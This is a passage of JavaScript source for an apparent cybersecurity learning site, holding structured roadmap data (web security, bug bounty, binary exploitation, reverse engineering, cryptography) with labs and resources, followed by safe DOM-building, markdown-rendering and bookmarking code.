          { name: "Linux Journey", url: "https://linuxjourney.com/", cost: "Free", note: "Short, structured Linux lessons" },
          { name: "CISA — Secure Our World", url: "https://www.cisa.gov/secure-our-world", cost: "Free", note: "Plain-language security basics" }
        ]
      },
      {
        lvl: "Part 2 — Intermediate Foundations: How Systems Implement Security",
        topics: [
          "Web architecture: frontend/backend, REST APIs, JSON, same-origin policy, CORS",
          "Authentication, sessions & access control: cookies, JWT, RBAC, least privilege",
          "Encoding vs encryption vs hashing: Base64/URL encoding, symmetric/asymmetric crypto, salts, TLS basics",
          "Linux administration: users/groups, sudo, services, systemd, logs, cron, firewalls, basic Bash",
          "Windows fundamentals: users/groups, NTFS permissions, UAC, Event Viewer, PowerShell basics",
          "Network traffic analysis with Wireshark: packets, capture vs display filters, following a TCP stream",
          "Intercepting proxies & request tooling: Burp Suite Community, curl, Git",
          "Basic security-testing methodology: scope, evidence, vulnerability vs false positive, reporting"
        ],
        goals: [
          "Build/inspect a login system in a local demo app and trace session creation and logout",
          "Explain cookie security attributes (HttpOnly, Secure, SameSite) and token- vs session-based auth",
          "Calculate and compare SHA-256 hashes; explain why passwords need salted hashing, not plain hashing",
          "Read authentication/system logs and write a basic Bash script",
          "Capture your own traffic in Wireshark and identify DNS, TCP and HTTP packets",
          "Intercept and modify a request in a deliberately vulnerable app using Burp Suite",
          "Identify one access-control mistake in an authorized lab and write it up"
        ],
        labs: [
          "PortSwigger Web Security Academy — authentication, sessions & access-control labs (free)",
          "OWASP Juice Shop, self-hosted on your VM",
          "Wireshark capture-and-analyze exercise on your own network traffic",
          "TryHackMe — Windows Fundamentals + Linux rooms (free)"
        ],
        resources: [
          { name: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security", cost: "Free", note: "The core web-security lab library for this stage" },
          { name: "OWASP Juice Shop", url: "https://owasp.org/www-project-juice-shop/", cost: "Free, open source", note: "Deliberately vulnerable app, run locally" },
          { name: "Burp Suite Community Edition", url: "https://portswigger.net/burp/communitydownload", cost: "Free", note: "Intercepting proxy" },
          { name: "Wireshark", url: "https://www.wireshark.org/", cost: "Free", note: "Packet capture & analysis" },
          { name: "OWASP Cheat Sheet Series", url: "https://cheatsheetseries.owasp.org/", cost: "Free", note: "Auth, session and authorization references" },
          { name: "Microsoft Learn — Windows & PowerShell", url: "https://learn.microsoft.com/en-us/training/", cost: "Free", note: "Windows fundamentals" },
          { name: "Git", url: "https://git-scm.com/doc", cost: "Free", note: "Track your lab notes and scripts" }
        ]
      },
      {
        lvl: "Part 3 — Advanced Foundations: Independent Investigation & Specialization Prep",
        topics: [
          "Full assessment methodology: scope, rules of engagement, asset inventory, risk, reporting",
          "Root-cause vulnerability analysis: input validation, misconfig, access-control flaws, CVE/CVSS basics",
          "Independent problem-solving: reading docs, hypothesis testing, log analysis, reproducing bugs",
          "Survey of specializations: Web, Network, Forensics, Reverse Engineering, Cryptography, Malware Analysis, Cloud, OSINT, Blue Team, Penetration Testing",
          "CTF participation across 2+ categories, with real writeups",
          "Ethics, legal boundaries & responsible disclosure — authorization is always non-negotiable"
        ],
        goals: [
          "Prepare a basic assessment plan (scope, assets, rules) for a fictional organization",
          "Explain the root cause of a lab vulnerability, not just its symptom",
          "Solve 5+ beginner CTF challenges across 2+ categories, at least 2 without a walkthrough",
          "Produce 2 clear technical writeups and one full vulnerability report",
          "Complete one independent, authorized assessment of a vulnerable app end-to-end",
          "Pick one specialization and identify its prerequisites"
        ],
        labs: [
          "picoCTF — General Skills, Web, Crypto, Forensics beginner challenges",
          "Full independent assessment of a vulnerable training app (Juice Shop / crAPI), written up as a report",
          "Browse CTFtime for a beginner-friendly live event to attempt"
        ],
        resources: [
          { name: "picoCTF", url: "https://picoctf.org/", cost: "Free", note: "Beginner-oriented CTF with an always-open practice gym" },
          { name: "CTFtime", url: "https://ctftime.org/", cost: "Free", note: "Find live, beginner-friendly CTF events" },
          { name: "NIST SP 800-115", url: "https://csrc.nist.gov/pubs/sp/800/115/final", cost: "Free", note: "Security-testing methodology reference" },
          { name: "CVE / FIRST CVSS", url: "https://www.cve.org/", cost: "Free", note: "Vulnerability identifiers & severity scoring" },
          { name: "Markdown Guide", url: "https://www.markdownguide.org/", cost: "Free", note: "For clean, reproducible writeups" }
        ]
      }
    ],
    milestones: [
      "Completed the Stage 1 project: documented a full computer-to-web communication, DNS through HTTP, with a Python log-parsing script",
      "Completed the Stage 2 project: analyzed a deliberately vulnerable web app — architecture, auth, sessions, one validated finding, one report",
      "Completed the Stage 3 project: an independent, authorized security assessment with a professional report you can defend without a walkthrough",
      "Solved 10+ beginner challenges across 2+ categories and wrote at least 2 real writeups",
      "Selected one specialization (e.g. Web Security, Network Security, Digital Forensics) and know its prerequisites"
    ]
  },
  {
    id: "rm-web", title: "Web Security Roadmap",
    summary: "Zero to advanced, research-oriented web application security — not just tool usage or reproducing known demos. Philosophy: understand the technology → understand its security boundaries → identify trust assumptions → discover weaknesses → validate impact → find the root cause → fix it → verify the fix. Three parts, ~830–1,260 focused hours total (9 months–1.3 years at 20 hrs/week) — completing Part 1 and Part 2 alone already makes you a practically capable web security tester.",
    prereq: [
      "Finish (or already know the material in) the Beginner Cybersecurity Roadmap above — this roadmap assumes you're comfortable with Linux basics, networking and core HTTP concepts",
      "Basic computer/OS usage and the ability to install applications and manage files",
      "Basic command-line navigation",
      "Familiarity with one programming language is helpful, but not mandatory to start",
      "Ability to read technical documentation in English, and willingness to investigate unfamiliar technical behavior",
      "Recommended free setup: VS Code, Firefox Developer Edition, Burp Suite Community, Docker, Git — do not buy a VPS, domain, premium proxy or paid scanner for Part 1 or Part 2"
    ],
    res: ["http-fundamentals", "sop-cors", "sql-injection", "xss-output-encoding", "access-control-family"],
    budget: {
      note: "PortSwigger Web Security Academy, OWASP (Juice Shop, WebGoat, crAPI, WSTG, ASVS), MDN and official framework docs cover the entire required curriculum for free. TryHackMe and Hack The Box are included throughout as the platforms most people actually practice on — their free tiers are enough to follow this roadmap, and their paid tiers (plus PentesterLab/Burp Pro in Part 3) are optional extras for extra guided content, not requirements.",
      total: "Optional add-ons if you want them: TryHackMe Premium ≈ $10/mo (≈৳1,220), Hack The Box VIP/Academy ≈ $14–20/mo (≈৳1,700–2,440), PentesterLab PRO ≈ $19.99/mo (≈৳2,439) or ≈$199.99/yr (≈৳24,399), Burp Suite Professional — price varies. None are required; pick at most one at a time if you want extra guided practice beyond the free resources listed in each part below."
    },
    stages: [
      {
        lvl: "Part 1 — Web Security Foundations (180–260 hrs)",
        topics: [
          "Internet, networking & HTTP: client-server model, DNS, TCP/UDP, proxies/CDNs, HTTP methods/headers/status codes, HTTP/1.1–2–3, TLS basics",
          "Cookies, sessions & browser boundaries: SOP vs CORS, CSP/CORP/COOP/COEP, HSTS, cookie attributes, browser storage",
          "Frontend technologies: HTML/CSS contexts, JavaScript fundamentals (scope, prototypes, async), DOM, Fetch/XHR, postMessage, WebSockets",
          "Backend & architecture: Node.js/Express request lifecycle, SQL & NoSQL databases and parameterization, REST/GraphQL, microservices, serverless",
          "Security principles: CIA triad, authN vs authZ, least privilege, defense in depth, trust boundaries, threat modeling, OWASP Top 10",
          "Tooling: Burp Suite (proxy, Repeater, Intruder, Decoder), browser DevTools, curl, ZAP, ffuf, Nmap, Postman, Git",
          "Introductory vulnerability classes: injection concepts, auth/access-control basics, information disclosure & misconfiguration",
          "Practice apps: OWASP Juice Shop, WebGoat, PortSwigger Essential Skills",
          "Capstone: build your own small app (auth, roles, REST API, DB) and run a first security review on it"
        ],
        goals: [
          "Explain the full journey from typing a URL to receiving a rendered page, including DNS, TCP, TLS and HTTP",
          "Explain SOP vs CORS and what a browser does and does not enforce",
          "Read and trace unfamiliar frontend and backend code, including how user input reaches a database query",
          "Use Burp Repeater and browser DevTools independently to capture, modify and reproduce a request",
          "Build a working app with registration, login, roles, a REST API and a database — then find and fix 5+ weaknesses in it"
        ],
        labs: [
          "PortSwigger Essential Skills + introductory Academy topics",
          "OWASP Juice Shop and WebGoat, deployed locally",
          "Capture and analyze 30+ real HTTP requests in Burp",
          "Build the Part 1 capstone app (Node/Express + Postgres or similar) and self-review it"
        ],
        resources: [
          { name: "Visual Studio Code", url: "https://code.visualstudio.com/", cost: "Free", note: "Code editing and debugging" },
          { name: "Firefox Developer Edition", url: "https://www.mozilla.org/firefox/developer/", cost: "Free", note: "Browser DevTools & web debugging" },
          { name: "Burp Suite Community Edition", url: "https://portswigger.net/burp/communitydownload", cost: "Free", note: "HTTP interception & manual testing" },
          { name: "Docker", url: "https://docs.docker.com/", cost: "Free options", note: "Run vulnerable apps locally" },
          { name: "Git", url: "https://git-scm.com/doc", cost: "Free", note: "Version control & source review" },
          { name: "MDN Web Docs", url: "https://developer.mozilla.org/en-US/docs/Web", cost: "Free", note: "HTTP, HTML, CSS, JS, DOM reference" },
          { name: "Node.js + Express", url: "https://expressjs.com/", cost: "Free", note: "Backend practice stack for the capstone" },
          { name: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security", cost: "Free", note: "Essential Skills + introductory labs" },
          { name: "OWASP Juice Shop", url: "https://owasp.org/www-project-juice-shop/", cost: "Free, open source", note: "Practice app across frontend/backend/API bugs" },
          { name: "OWASP WebGoat", url: "https://owasp.org/www-project-webgoat/", cost: "Free, open source", note: "Guided lessons with remediation" },
          { name: "TryHackMe — Cyber Security 101 path", url: "https://tryhackme.com/path/outline/cybersecurity101", cost: "Free rooms · Premium optional (~$10/mo ≈ ৳1,220)", note: "Guided, beginner-friendly computer/network/web-fundamentals path — pairs well with PortSwigger Essential Skills" }
        ]
      },
      {
        lvl: "Part 2 — Practical Web Vulnerability Discovery (300–450 hrs)",
        topics: [
          "Methodology: attack-surface mapping, endpoint/parameter discovery, manual testing baselines, scanner limitations",
          "Injection family: SQL injection (error/UNION/blind/time-based), NoSQL injection, XSS (reflected/stored/DOM), command injection, SSTI",
          "Server-side vulnerabilities: SSRF, XXE, path traversal & LFI/RFI, file upload flaws, insecure deserialization, open redirect, host-header & CRLF injection",
          "Authentication & sessions: password storage, MFA, session lifecycle, OAuth 2.0 + PKCE, OpenID Connect, JWT structure and verification",
          "Authorization, IDOR & business logic: RBAC/ABAC, IDOR, BOLA, BFLA, multi-tenant isolation, workflow/business-rule abuse",
          "API security: REST API testing, GraphQL (introspection, depth/complexity), WebSocket security (CSWSH), webhook signature verification",
          "Client-side security: DOM-based vulnerabilities, prototype pollution, postMessage validation, React/Angular/Vue security considerations",
          "Professional practice: vulnerability reporting, secure code review (Semgrep, CodeQL), remediation and retesting",
          "Capstone: a full independent assessment of an unfamiliar vulnerable app — mapping, auth/authz testing, API review, evidence, root cause, fixes, retest"
        ],
        goals: [
          "Complete 80%+ of the relevant PortSwigger Apprentice and Practitioner labs across the core vulnerability families without reading solutions first",
          "Using two separate test accounts, demonstrate correct resource isolation and find a missing object/function/property-level authorization check",
          "Assess a REST and a GraphQL API end-to-end: endpoints, auth, authorization, input validation, rate limiting",
          "Write 5 reproducible vulnerability reports with root cause, impact and remediation, then verify the fixes",
          "Produce one full independent assessment report of an unfamiliar app: scope, architecture, findings, risk, remediation, retest"
        ],
        labs: [
          "PortSwigger Web Security Academy — SQLi, XSS, SSRF, auth, access control, API, business logic, deserialization labs",
          "OWASP crAPI for API/microservice-specific vulnerabilities",
          "OWASP Juice Shop access-control and business-logic challenges",
          "Part 2 capstone: independent assessment + professional report of a vulnerable app you haven't seen before"
        ],
        resources: [
          { name: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security", cost: "Free", note: "Core vulnerability-family labs (registration needed for lab tracking)" },
          { name: "OWASP crAPI", url: "https://github.com/OWASP/crAPI", cost: "Free, open source", note: "API & microservice vulnerabilities" },
          { name: "OWASP WSTG / ASVS / API Security Top 10", url: "https://owasp.org/www-project-web-security-testing-guide/", cost: "Free", note: "Testing methodology & verification standards" },
          { name: "OWASP ZAP", url: "https://www.zaproxy.org/", cost: "Free", note: "Automated + manual scanning, cross-check your manual findings" },
          { name: "ffuf", url: "https://github.com/ffuf/ffuf", cost: "Free", note: "Authorized content discovery" },
          { name: "Postman", url: "https://www.postman.com/", cost: "Free tier", note: "API client for manual testing" },
          { name: "Semgrep", url: "https://semgrep.dev/docs/", cost: "Free (Community)", note: "Static code review for the remediation module" },
          { name: "HackerOne Hacktivity", url: "https://hackerone.com/hacktivity", cost: "Free", note: "Real public report examples for the reporting module" },
          { name: "TryHackMe — Web Application Pentesting path", url: "https://tryhackme.com/path/outline/webapppentesting", cost: "Free rooms · Premium optional (~$10/mo ≈ ৳1,220)", note: "Guided rooms covering the same vulnerability families as this part" },
          { name: "Hack The Box — Starting Point & Academy", url: "https://referral.hackthebox.com/mzX9uJ6", cost: "Free tier · VIP/Academy optional (~$14–20/mo ≈ ৳1,700–2,440)", note: "Realistic boxes and structured web-exploitation modules — good for testing yourself beyond guided labs" },
          { name: "HTB Academy — path #17", url: "https://academy.hackthebox.com/app/paths/17", cost: "Free intro modules · paid modules/subscription for the rest (~$14–20/mo ≈ ৳1,700–2,440)", note: "Structured, guided web-exploitation path matching this part's vulnerability families" }
        ]
      },
      {
        lvl: "Part 3 — Advanced Web Security Research (350–550 hrs · advanced)",
        topics: [
          "Advanced HTTP & protocols: request smuggling/desynchronization, web cache poisoning & deception, HTTP/3 and QUIC",
          "Advanced auth research: OAuth/OIDC threat modeling, advanced JWT/JOSE issues, cross-service and multi-tenant authorization",
          "Race conditions & complex business logic: TOCTOU, distributed workflow invariants, state-machine abuse",
          "Advanced server-side research: SSRF with parser/DNS edge cases, parser-differential deserialization, document/file-processing pipelines",
          "Distributed & cloud-integrated apps: microservices trust boundaries, serverless security, cloud IAM/storage/network integration",
          "Advanced frontend/browser security: site isolation, Trusted Types, WebAssembly security, browser extension security",
          "AI-integrated application security: LLM app architecture, prompt injection, RAG security, MCP/multi-agent tool security",
          "Research skills: static analysis (Semgrep/CodeQL) and fuzzing, dependency/supply-chain security, reproducing published research",
          "Independent vulnerability research project, published as a technical research note",
          "Optional specialization tracks: browser engine security, WebAssembly internals, advanced HTTP research, cloud security, LLM/MCP security — pursued by interest, not required of everyone"
        ],
        goals: [
          "Explain how request smuggling, cache poisoning and parser differentials arise from components disagreeing about message boundaries",
          "Threat-model an OAuth/OIDC integration and a multi-tenant authorization design, and find incorrect trust assumptions in a lab",
          "Produce a security architecture review of a small multi-service (or serverless/cloud-integrated) application you build yourself",
          "Identify prompt-injection risk in an LLM-integrated app and design independent authorization controls around its tools",
          "Complete one independent research project end-to-end: hypothesis, reproduction environment, root cause, impact, remediation, written up as a research note",
          "Pass a final unfamiliar-application exam: map it, test auth/authz/API/client-side, find real weaknesses, write evidence-backed findings with fixes, and retest — with no category hints given beforehand"
        ],
        labs: [
          "Advanced PortSwigger Academy labs: request smuggling, cache poisoning/deception, OAuth, JWT, race conditions",
          "Build a small multi-service or serverless demo app and review its trust boundaries",
          "Build a local LLM/RAG or MCP-connected mock app and assess prompt-injection and tool-authorization risk",
          "One independent research project reproducing or extending a published finding"
        ],
        resources: [
          { name: "PortSwigger Research + advanced Academy labs", url: "https://portswigger.net/research", cost: "Free", note: "Smuggling, cache attacks, OAuth, JWT, race conditions" },
          { name: "OWASP GenAI Security Project / LLM Top 10", url: "https://owasp.org/www-project-top-10-for-large-language-model-applications/", cost: "Free", note: "Prompt injection, RAG and agent/tool security" },
          { name: "Google Project Zero Blog", url: "https://googleprojectzero.blogspot.com/", cost: "Free", note: "Published research to study and reproduce" },
          { name: "arXiv — Computer Security", url: "https://arxiv.org/list/cs.CR/recent", cost: "Free", note: "Academic research papers" },
          { name: "CodeQL", url: "https://codeql.github.com/docs/", cost: "Free", note: "Deeper static analysis for source-code research" },
          { name: "AWS / Microsoft / Google cloud security docs", url: "https://aws.amazon.com/architecture/security-identity-compliance/", cost: "Free", note: "Cloud-integrated application security" },
          { name: "PentesterLab PRO", url: "https://pentesterlab.com/pro", cost: "Optional — ≈$19.99/mo (≈৳2,439) or ≈$199.99/yr (≈৳24,399)", note: "Useful extra CVE-based exercises; not required — free alternative is PortSwigger + OWASP" },
          { name: "Burp Suite Professional", url: "https://portswigger.net/burp/pro", cost: "Optional — price varies", note: "Only worth it once Community Edition is a genuine workflow bottleneck" },
          { name: "HTB Academy — path #405", url: "https://academy.hackthebox.com/app/paths/405", cost: "Free intro modules · paid modules/subscription for the rest (~$14–20/mo ≈ ৳1,700–2,440)", note: "Advanced, exam-assessed path matching this part's research-level depth" },
          { name: "TryHackMe — Web Application Red Teaming path", url: "https://tryhackme.com/path/outline/webappredteaming", cost: "Free rooms · Premium optional (~$10/mo ≈ ৳1,220)", note: "Realistic, less-guided rooms for chaining findings into impact at an advanced level" }
        ]
      }
    ],
    milestones: [
      "Part 1 capstone: built and self-assessed your own app (auth, roles, REST API, DB) and fixed 5+ deliberately introduced weaknesses",
      "Part 2 capstone: completed an independent assessment of an unfamiliar vulnerable app with a full professional report (scope, findings, root cause, risk, remediation, retest)",
      "Completed 80%+ of the core PortSwigger Apprentice/Practitioner labs without walkthroughs, across injection, XSS, access control, auth, SSRF and API families",
      "Wrote 5+ reproducible vulnerability reports and verified their fixes",
      "Part 3: completed one independent vulnerability-research project, published as a technical research note",
      "Passed a final unfamiliar-application exam with no vulnerability categories disclosed beforehand — proof of investigation ability, not memorized lab titles"
    ]
  },
  {
    id: "rm-bounty", title: "Bug Bounty Hunter Roadmap",
    summary: "Process, judgement and communication matter as much as technique. Reward is never guaranteed.",
    prereq: ["Web Security Roadmap (beginner and intermediate stages)", "Strong reading discipline for policies"],
    res: ["bounty-read-scope", "access-control-family", "tpl-writeup"],
    stages: [
      { lvl: "Beginner", topics: ["Reading scope and rules of engagement", "Setting up a proxy and a research journal", "Writing clear, minimal reproduction steps"], goals: ["Test only in-scope assets, every time"], labs: ["PortSwigger Academy access-control labs", "Your own local test apps", "TryHackMe — Jr Penetration Tester path (free rooms)"] },
      { lvl: "Intermediate", topics: ["Recon workflow and attack-surface mapping", "Manual testing checklist", "Validating impact before reporting"], goals: ["Produce a high-quality report for a lab finding"], labs: ["OWASP crAPI", "OWASP Juice Shop", "Hack The Box — Starting Point (free tier) for recon/exploitation practice"] },
      { lvl: "Advanced", topics: ["Automation that respects program rules", "Duplicate handling and triage communication", "Chaining bugs into real impact (in labs)"], goals: ["Understand how triage teams rate severity"], labs: ["Self-built multi-service test app", "HackerOne Hacktivity and public disclosed reports for real-world patterns"] }
    ],
    milestones: ["Wrote a real report template", "Practised a full recon-to-report loop on a lab target"]
  },
  {
    id: "rm-pwn", title: "PWN / Binary Exploitation Roadmap",
    summary: "From architecture basics to code-reuse exploitation, always inside your own lab.",
    prereq: ["Basic C and Linux command line", "Comfort debugging with GDB"],
    res: ["pwn-mitigations"],
    stages: [
      { lvl: "Beginner", topics: ["x86-64 architecture and calling conventions", "Stack layout and registers", "GDB + pwndbg/GEF workflow"], goals: ["Set a breakpoint and read a crash"], labs: ["pwn.college introductory modules", "TryHackMe — Binary Exploitation / Buffer Overflow rooms (free)"] },
      { lvl: "Intermediate", topics: ["Stack buffer overflows", "checksec and mitigations", "Format string bugs"], goals: ["Find an offset with a cyclic pattern"], labs: ["pwn.college memory-error modules", "Hack The Box — Starting Point & easy pwn machines (free tier)"] },
      { lvl: "Advanced", topics: ["Return-oriented programming", "Info leaks and ASLR bypass", "Heap basics"], goals: ["Build a working ROP chain in a lab"], labs: ["pwn.college advanced modules", "HTB Academy — Intro to Binary Exploitation module (optional, paid)"] }
    ],
    milestones: ["Compiled and exploited your own vulnerable C program"]
  },
  {
    id: "rm-reverse", title: "Reverse Engineering Roadmap",
    summary: "Learning to understand software without its source.",
    prereq: ["Basic C and assembly reading"],
    res: [],
    stages: [
      { lvl: "Beginner", topics: ["Assembly basics", "ELF/PE file formats", "Static analysis with Ghidra"], goals: ["Open a binary and identify main"], labs: ["Your own small compiled programs", "TryHackMe — Reversing ELF / Intro to RE rooms (free)"] },
      { lvl: "Intermediate", topics: ["Dynamic analysis and debugging", "Obfuscation awareness"], goals: ["Combine static and dynamic analysis on a lab binary"], labs: ["Malware-Traffic-Analysis.net PCAP exercises", "Hack The Box — reversing challenges (free tier)"] },
      { lvl: "Advanced", topics: ["Anti-analysis awareness", "Intro to Android reverse engineering"], goals: ["Document a full analysis of a self-built binary"], labs: ["Self-built lab binaries", "HTB Academy — Reverse Engineering modules (optional, paid)"] }
    ],
    milestones: ["Wrote a static-plus-dynamic analysis of your own binary"]
  },
  {
    id: "rm-crypto", title: "Cryptography Roadmap",
    summary: "Foundations that let you spot implementation mistakes, not just recognise algorithms.",
    prereq: ["Basic Python", "Comfort with modular arithmetic"],
    res: ["crypto-encoding-hashing"],
    stages: [
      { lvl: "Beginner", topics: ["Modular arithmetic and number theory", "Encoding vs encryption vs hashing", "Classical ciphers (Caesar, Vigenere, XOR)"], goals: ["Recognise common encodings by inspection"], labs: ["CryptoHack introductory challenges", "picoCTF cryptography challenges", "TryHackMe — Cryptography Basics room (free)"] },
      { lvl: "Intermediate", topics: ["RSA mechanics and common weak-key cases", "Hashing, HMAC and signatures"], goals: ["Explain when a small exponent is and is not a weakness"], labs: ["CryptoHack RSA challenges", "Hack The Box — crypto-category challenges (free tier)"] },
      { lvl: "Advanced", topics: ["Implementation mistakes", "Block cipher modes and pitfalls"], goals: ["Identify a mistake from the given parameters alone"], labs: ["Cryptopals challenges"] }
    ],
    milestones: ["Completed a full CryptoHack introductory course"]
  }
];

/* ========================= 5. ENGINE ========================= */
const SUBCATS = new Set(CATEGORIES.flatMap(c => c.subs));
const CAT_BY_ID = Object.fromEntries(CATEGORIES.map(c => [c.id, c]));
const RES_BY_ID = Object.fromEntries(RESOURCES.map(r => [r.id, r]));

/* ---- tiny safe DOM builder (never uses innerHTML with content) ---- */
function el(tag, attrs, ...kids){
  const n = document.createElement(tag);
  if (attrs) for (const [k, v] of Object.entries(attrs)) {
    if (v == null || v === false) continue;
    if (k === "class") n.className = v;
    else if (k === "text") n.textContent = v;
    else if (k === "html") { /* intentionally unused with content */ }
    else if (k.startsWith("on") && typeof v === "function") n.addEventListener(k.slice(2), v);
    else n.setAttribute(k, v === true ? "" : v);
  }
  const add = kid => {
    if (kid == null || kid === false) return;
    n.append(kid instanceof Node ? kid : document.createTextNode(String(kid)));
  };
  (Array.isArray(kids) ? kids : [kids]).flat(Infinity).forEach(add);
  return n;
}
function clear(node){ while (node.firstChild) node.removeChild(node.firstChild); }
function safeUrl(u){
  if (!u) return null;
  try {
    const x = new URL(u, location.href);
    return (x.protocol === "https:" || x.protocol === "http:") ? x.href : null;
  } catch { return null; }
}

/* ---- bookmarks (localStorage, guarded) ---- */
const BM = new Set();
try { JSON.parse(localStorage.getItem("ss_bookmarks") || "[]").forEach(id => BM.add(id)); } catch {}
function saveBM(){ try { localStorage.setItem("ss_bookmarks", JSON.stringify([...BM])); } catch {} }
function toggleBM(id){ if (BM.has(id)) BM.delete(id); else BM.add(id); saveBM(); rerender(); }

/* ---- lightweight inline/markdown renderer ---- */
function inline(text){
  // handles {{code}}, **bold**, [text](url), [[id]] — returns array of Nodes
  const out = [];
  let rest = String(text);
  const patterns = [
    { re: /\{\{([\s\S]+?)\}\}/, fn: m => el("code", null, m[1]) },
    { re: /\*\*([\s\S]+?)\*\*/, fn: m => el("strong", null, m[1]) },
    { re: /\[\[([a-z0-9\-]+)\]\]/, fn: m => {
        const target = RES_BY_ID[m[1]];
        return target ? el("a", { href: "#/library/" + m[1] }, target.title) : el("span", { class: "unv", text: m[1] });
    } },
    { re: /\[([^\]]+)\]\((https?:\/\/[^)\s]+)\)/, fn: m => {
        const href = safeUrl(m[2]);
        return href ? el("a", { href, target: "_blank", rel: "noopener noreferrer" }, m[1]) : el("span", { class: "unv", text: m[1] });
    } }
  ];
  while (rest.length){
    let best = null;
    for (const p of patterns){
      const m = p.re.exec(rest);
      if (m && (!best || m.index < best.m.index)) best = { p, m };
    }
    if (!best){ out.push(document.createTextNode(rest)); break; }
    if (best.m.index > 0) out.push(document.createTextNode(rest.slice(0, best.m.index)));
    out.push(best.p.fn(best.m));
    rest = rest.slice(best.m.index + best.m[0].length);
  }
  return out;
}
function inlineLine(text){ return inline(text); }

function highlightCode(code, lang){
  // Very small highlighter: comments, strings, numbers, a few keywords. Returns array of Nodes.
  const cls = { c: "tk-c", s: "tk-s", n: "tk-n", k: "tk-k" };
  const rules = [
    { name: "c", re: /(?:^|[^\w])(?:--.*|#.*?$|\/\/.*?$)/gm },
    { name: "s", re: /"(?:[^"\\]|\\.)*"|'(?:[^'\\]|\\.)*'|`(?:[^`\\]|\\.)*`/g },
    { name: "n", re: /\b0x[0-9a-fA-F]+\b|\b\d+(?:\.\d+)?\b/g },
    { name: "k", re: /\b(?:SELECT|WHERE|UNION|FROM|INSERT|UPDATE|DELETE|import|def|return|class|if|else|for|while|try|except|with|as|from|HTTP\/1\.1|GET|POST|PUT|PATCH|DELETE|OPTIONS)\b/g }
  ];
  const marks = [];
  for (const r of rules){
    let m;
    while ((m = r.re.exec(code))) marks.push({ s: m.index, e: m.index + m[0].length, name: r.name });
  }
  marks.sort((a, b) => a.s - b.s || a.e - b.e);
  const out = [];
  let pos = 0;
  let lastEnd = -1;
  for (const mk of marks){
    if (mk.s < pos) continue;
    if (mk.s < lastEnd) continue;
    if (mk.s > pos) out.push(document.createTextNode(code.slice(pos, mk.s)));
    out.push(el("span", { class: cls[mk.name] }, code.slice(mk.s, mk.e)));
    pos = mk.e;
    lastEnd = mk.e;
  }
  if (pos < code.length) out.push(document.createTextNode(code.slice(pos)));
  return out;
}

function renderBody(body){
  const wrap = el("div", { class: "prose" });
  const lines = body.replace(/^\n+|\n+$/g, "").split("\n");
  let i = 0;
  const flushList = (items, ordered) => {
    const L = el(ordered ? "ol" : "ul");
    items.forEach(t => L.append(el("li", null, inlineLine(t))));
    wrap.append(L);
  };
  while (i < lines.length){
    const line = lines[i];
    // code fence
    const fence = /^~~~\s*([\w+-]*)\s*$/.exec(line);
    if (fence){
      const lang = fence[1] || "";
      const start = i + 1;
      i++;
      while (i < lines.length && !/^~~~\s*$/.test(lines[i])) i++;
      const code = lines.slice(start, i).join("\n");
      i++; // skip closing fence
      const pre = el("pre");
      const codeEl = el("code");
      highlightCode(code, lang).forEach(n => codeEl.append(n));
      pre.append(codeEl);
      const head = el("div", { class: "code-head" }, el("span", null, lang || "code"));
      const copyBtn = el("button", { class: "copy", type: "button", onclick: async () => {
        try { await navigator.clipboard.writeText(code); copyBtn.textContent = "Copied"; }
        catch { copyBtn.textContent = "Copy failed"; }
        setTimeout(() => copyBtn.textContent = "Copy", 1200);
      } }, "Copy");
      head.append(copyBtn);
      wrap.append(el("div", { class: "code" }, head, pre));
      continue;
    }
    // heading
    const h2 = /^##\s+(.*)$/.exec(line);
    if (h2){ wrap.append(el("h2", null, inlineLine(h2[1]))); i++; continue; }
    const h3 = /^###\s+(.*)$/.exec(line);
    if (h3){ wrap.append(el("h3", null, inlineLine(h3[1]))); i++; continue; }
    // blockquote note
    if (/^>\s?/.test(line)){
      const buf = [];
      while (i < lines.length && /^>\s?/.test(lines[i])){ buf.push(lines[i].replace(/^>\s?/, "")); i++; }
      wrap.append(el("div", { class: "note" }, inlineLine(buf.join(" "))));
      continue;
    }
    // ordered list
    if (/^\d+\.\s+/.test(line)){
      const items = [];
      while (i < lines.length && /^\d+\.\s+/.test(lines[i])){ items.push(lines[i].replace(/^\d+\.\s+/, "")); i++; }
      flushList(items, true);
      continue;
    }
    // unordered list
    if (/^-\s+/.test(line)){
      const items = [];
      while (i < lines.length && /^-\s+/.test(lines[i])){ items.push(lines[i].replace(/^-\s+/, "")); i++; }
      flushList(items, false);
      continue;
    }
    // blank
    if (/^\s*$/.test(line)){ i++; continue; }
    // paragraph
    const buf = [];
    while (i < lines.length && lines[i].trim() !== "" && !/^~~~|^##\s|^###\s|^-\s|^\d+\.\s|^>\s?/.test(lines[i])){
      buf.push(lines[i]);
      i++;
    }
    wrap.append(el("p", null, inlineLine(buf.join(" "))));
  }
  return wrap;
}

/* ---- card builders ---- */
function catName(id){ return CAT_BY_ID[id]?.name || id; }
function badge(text, cls){ return el("span", { class: "badge " + (cls || "") }, text); }
function tagsRow(tags){
  if (!tags || !tags.length) return null;
  return el("div", { class: "tags" }, tags.map(t => el("span", { class: "tag" }, t)));
}
function resCard(r){
  const bm = el("button", {
    class: "bm", type: "button",
    "aria-pressed": BM.has(r.id) ? "true" : "false",
    "aria-label": "Bookmark " + r.title,
    onclick: () => toggleBM(r.id)
  }, BM.has(r.id) ? "★ Saved" : "☆ Save");
  const badges = el("div", { class: "badges" },
    badge(r.diff, r.diff), badge(r.type),
    r.featured ? badge("Featured", "org") : null,
    r.origin ? badge(r.origin, "org") : null);
  const title = el("h3", null, el("a", { href: "#/library/" + r.id }, r.title));
  const meta = el("div", { class: "meta" }, catName(r.cat) + " · " + r.sub + (r.event ? " · " + r.event : "") + (r.date ? " · " + r.date : ""));
  return el("article", { class: "card" }, bm, badges, title, el("p", null, r.desc), tagsRow(r.tags), meta);
}

/* ---- HERO ---- */
function viewHome(){
  const main = document.getElementById("main");
  clear(main);
  const tpl = document.getElementById("t-hero").content.cloneNode(true);
  main.append(tpl);
  const stats = main.querySelector("#hero-stats");
  if (stats) stats.textContent = `${RESOURCES.length} resources · ${TOOLS.length} tools · ${PLATFORMS.length} practice platforms · ${ROADMAPS.length} roadmaps`;
}

/* ---- LIBRARY (searchable / filterable) ---- */
const F = { q: "", cat: "", sub: "", diff: "", type: "", origin: "", bm: false };

function viewLibrary(){
  const main = document.getElementById("main");
  clear(main);

  const qInput = el("input", { type: "search", class: "q", placeholder: "Search title, description, tags…", value: F.q, "aria-label": "Search resources" });
